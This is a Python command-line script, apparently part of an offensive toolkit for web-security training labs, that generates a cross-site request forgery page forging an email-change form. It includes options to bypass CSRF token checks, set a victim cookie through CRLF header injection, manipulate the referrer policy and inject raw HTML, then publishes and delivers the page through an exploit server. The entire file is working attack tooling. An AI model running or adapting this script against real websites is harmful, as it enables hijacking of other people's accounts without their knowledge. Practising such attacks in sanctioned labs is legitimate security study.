#!/usr/bin/env python3
import argparse

from .. import exploit_server
from ..client import base_parser, kv, origin
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", help="exploit server URL")
    ap.add_argument("--action", default="/my-account/change-email", help="forged form action path")
    ap.add_argument("--field", action="append", metavar="KEY=VALUE", help="forged form field, repeatable (default email=attacker@evil-user.net)")
    ap.add_argument("--method", default="POST")
    ap.add_argument("--token-name", default="csrf", help="CSRF token field name")
    ap.add_argument("--token-value", help="include a token field with this value (omit to send none)")
    ap.add_argument("--inject-name", help="name of a cookie set on the victim via CRLF header injection")
    ap.add_argument("--inject-value", help="value for --inject-name")
    ap.add_argument("--inject-path", default="/?search=test", help="reflecting endpoint the Set-Cookie is CRLF-injected into")
    ap.add_argument("--referrer", help="meta referrer policy, e.g. no-referrer or unsafe-url")
    ap.add_argument("--prefix", default="", help="raw HTML prepended before the form, e.g. a history.pushState script")
    ap.add_argument("--no-deliver", action="store_true")
    args = ap.parse_args()
    lab = origin(args.url)
    body = vectors.form_html(
        lab,
        args.action,
        kv(args.field or ["email=attacker@evil-user.net"]),
        method=args.method,
        token_name=args.token_name,
        token_value=args.token_value,
        inject_name=args.inject_name,
        inject_value=args.inject_value,
        inject_path=args.inject_path,
        referrer=args.referrer,
        prefix=args.prefix,
    )
    url = exploit_server.publish(origin(args.exploit), body, deliver=not args.no_deliver)
    print(url)
    print(body)


if __name__ == "__main__":
    main()
